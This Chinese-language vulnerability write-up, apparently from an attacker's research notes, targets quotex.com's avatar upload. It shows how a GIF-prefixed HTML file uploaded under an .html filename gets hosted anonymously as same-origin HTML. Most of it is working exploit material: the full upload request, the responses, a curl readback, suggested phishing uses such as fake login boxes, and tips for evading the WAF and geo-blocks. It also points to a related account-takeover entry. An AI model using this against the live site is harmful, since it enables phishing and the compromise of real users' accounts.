# quotex.com 头像上传：文件名扩展名可控 → 匿名同源 text/html 回吐

## 结论
`POST /api/v1/user/profile/avatar` 对上传件**只按内容嗅探**校验图片类型
（Laravel mimes：gif, jpeg, jpg, png, pdf），但**存储文件名沿用上传者给的扩展名**。
于是「有效 GIF 字节 + 任意 HTML 尾」+ `filename=av1404.html` 会生成
`avatar_<32hex>.html`，并且：

- `GET /en/user/avatar/view/{uid 分段}/{avatar_xxx.html}` **无需任何 Cookie** 返回 200
- `content-type: text/html; charset=utf-8`
- **无** `content-security-policy`（只有 `x-content-type-options: nosniff`、`x-frame-options: SAMEORIGIN`）
- 正文 sha256 == 上传字节 sha256（服务端不重编码）

即：任意普通注册用户可在 quotex.com 同源托管一个内容可控、匿名可访问的 HTML 页面。
影响面 = 同源 HTML 注入 / 界面伪装 / 钓鱼跳板（**不是 XSS**：sanitizer + CF WAF 把 JS 面挡死）。

## 前置条件
1. 任意自助注册的普通账号（`POST /api/v1/sign-up` JSON，无需入金/激活），持有 `laravel_session`。
   - 返回 `GENERAL_ERROR` 多为出口 IP 地区限制 → 换出口重注册。
2. 上传体以**有效图片魔数**开头（如 43B 的 1x1 GIF89a），否则 422。
3. 执行机有本地代理时 curl 加 `--noproxy '*'`；页面侧 TLS 指纹可用 `curl_cffi impersonate=safari17_0`。

## Step 1 上传（GIF 头 + HTML 尾，扩展名 .html）
```http
POST /api/v1/user/profile/avatar HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="file"; filename="av1404.html"
Content-Type: image/gif

GIF89a...(43B 有效 1x1 GIF)...<html><body>MARKER1404</body></html>
--B--
```
实测响应：
```json
HTTP/2 200
{"data":{"id":96503972, ...,
  "avatar":"https://quotex.com/en/user/avatar/view/27/93/05/69/avatar_586a6794ab03cd40e8e05836c7971960.html"}}
```
判据：**返回 URL 的扩展名是 .html**（与上传文件名一致），而不是 .jpg/.png。

## Step 2 匿名回读（核心判据）
```bash
curl -sS -D - --noproxy '*' \
  -H 'Accept: text/html,application/xhtml+xml,*/*;q=0.8' \
  'https://quotex.com/en/user/avatar/view/27/93/05/69/avatar_586a6794ab03cd40e8e05836c7971960.html'
```
实测响应头/体：
```
HTTP/2 200
content-type: text/html; charset=utf-8
content-length: 43
x-content-type-options: nosniff
x-frame-options: SAMEORIGIN
cf-cache-status: DYNAMIC
（无 content-security-policy）
```
正文 sha256 与上传字节逐字节一致（43B 基线，证据文件 anon_avatar_html_43B.hdr/.bin）。

判据四连（缺一不成立）：扩展名可控 + 匿名 200 + CT=text/html + 字节未改写。

## Step 3 影响面
- 该 URL 是 quotex.com 源内的**静态页面**，可直接投递给受害者（邮件/IM/工单/榜单头像位）。
- 头像 URL 还会出现在赛事参赛者榜单等展示面，被同站其他用户看到 → 曝光面更大。
- 页面内容完全由攻击者决定，可做同源登录框伪装、假公告、诱导下载。
- **不能**升级为该源的 JS 执行：见下方边界。

## 已验证的边界（别在这上面浪费时间）
| 尝试 | 结果 |
|---|---|
| 纯 HTML 内容（无图片头），任意扩展名 | `422 {"message":"The file must be a file of type: gif, jpeg, jpg, png, pdf."}` |
| GIF 头 + 含 `https://` / `data:` / `on*=` / `javascript:` 的内容 | 被服务端 sanitizer 处理，转存为 `.jpg` |
| 正文含 `<script>` / `onload=` / `onerror=alert(` | Cloudflare WAF 403 `Attention Required!`（约 4.5–5.7KB 页） |
| 未取得 | 可执行 JS（output encoding 未升级）；结论按 medium 计 |

## 失败排查
- **422**：正文没有有效图片魔数。改成 `GIF89a` 开头的真 GIF 字节再拼尾巴。
- **回读是 .jpg / 内容变了**：payload 里带了外链、事件处理器、`javascript:` 之类被 sanitizer 命中；建立内容特性矩阵逐项排除。
- **403 CF 页面**：JS 字面量触发 WAF。换无字面量构造，或改走同主体备用域上传（见工单附件条目 Step 2C）。
- **404**：avatar 路径按 2 位一段分目录（`27/93/05/69`）+ 文件名，必须用上传响应里的完整 URL。
- **字节不一致**：该端点做了重编码/栅格化 → 这个原语不存在，只剩图片替换。

## 与其他条目的关系
- `quotex-support-ticket-attachment-viewfile-stored-html-inject`：`/api/v1/files` + 工单 + **需登录**的 `view-file`，可同源执行 JS 并取 WS bearer 接管账户。入口、鉴权面、影响都不同。
- `quotex.com-头像-证件栅格化-delegate-层封路…`（negative）：只证否了 ImageMagick/Ghostscript delegate 命令执行；其中「扩展名伪装无效」指的是**内容类型校验**，与本条「存储扩展名可控」不冲突。